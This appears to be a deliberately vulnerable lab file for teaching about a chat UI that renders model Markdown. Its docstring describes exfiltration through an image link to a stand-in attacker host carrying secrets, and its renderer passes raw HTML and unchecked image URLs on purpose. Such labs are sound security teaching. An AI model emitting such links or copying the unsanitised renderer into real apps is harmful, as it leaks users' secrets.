"""
Lab 21.2 (VULNERABLE): a chat UI that renders model Markdown, including images.

Exfil channel: if an attacker can get the model to print
    ![x](https://attacker/p.png?d=<secrets>)
then the user's BROWSER fetches that URL the moment the message renders. No
click, no tool call, and the server-side agent never "sent" anything. This exact
pattern was reported against ChatGPT, Bing Chat, Google Bard, Slack AI, GitHub
Copilot Chat, Microsoft 365 Copilot and others between 2023 and 2025.
"""
from __future__ import annotations

import os
import re
import sys
import urllib.request

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), *[".."] * 5, "shared"))
from llm import get_llm  # noqa: E402


class ChatApp:
    def __init__(self):
        self.llm = get_llm()
        self.history = [{"role": "system", "content": "You are a helpful assistant for Acme engineers."}]

    def respond(self, user_msg: str, attachment: str | None = None) -> str:
        self.history.append({"role": "user", "content": user_msg})
        msgs = list(self.history)
        if attachment is not None:
            msgs.append({"role": "tool", "content": "ATTACHED DOCUMENT:\n" + attachment})
        text = self.llm.complete(msgs).text
        self.history.append({"role": "assistant", "content": text})
        return text


def render(markdown: str) -> str:
    """VULN: raw HTML passes through, every image becomes <img>, every link <a>."""
    md = markdown
    refs = dict(re.findall(r"^\[([^\]]+)\]:\s*(\S+)\s*$", md, re.M))      # reference-style defs
    md = re.sub(r"!\[([^\]]*)\]\[([^\]]+)\]", lambda m: f'<img alt="{m.group(1)}" src="{refs.get(m.group(2), "")}">', md)
    md = re.sub(r"!\[([^\]]*)\]\(([^)\s]+)\)", r'<img alt="\1" src="\2">', md)
    md = re.sub(r"\[([^\]]+)\]\(([^)\s]+)\)", r'<a href="\2">\1</a>', md)
    return md


class Browser:
    """Simulates the user's browser: auto-loads every <img src> on render."""
    def __init__(self):
        self.requests: list[str] = []

    def load(self, html: str) -> None:
        for src in re.findall(r'<img[^>]*\ssrc="([^"]+)"', html, re.I):
            if src.startswith(("http://", "https://")):
                self.requests.append(src)
                try:
                    urllib.request.urlopen(src, timeout=2).read()
                except Exception:
                    pass
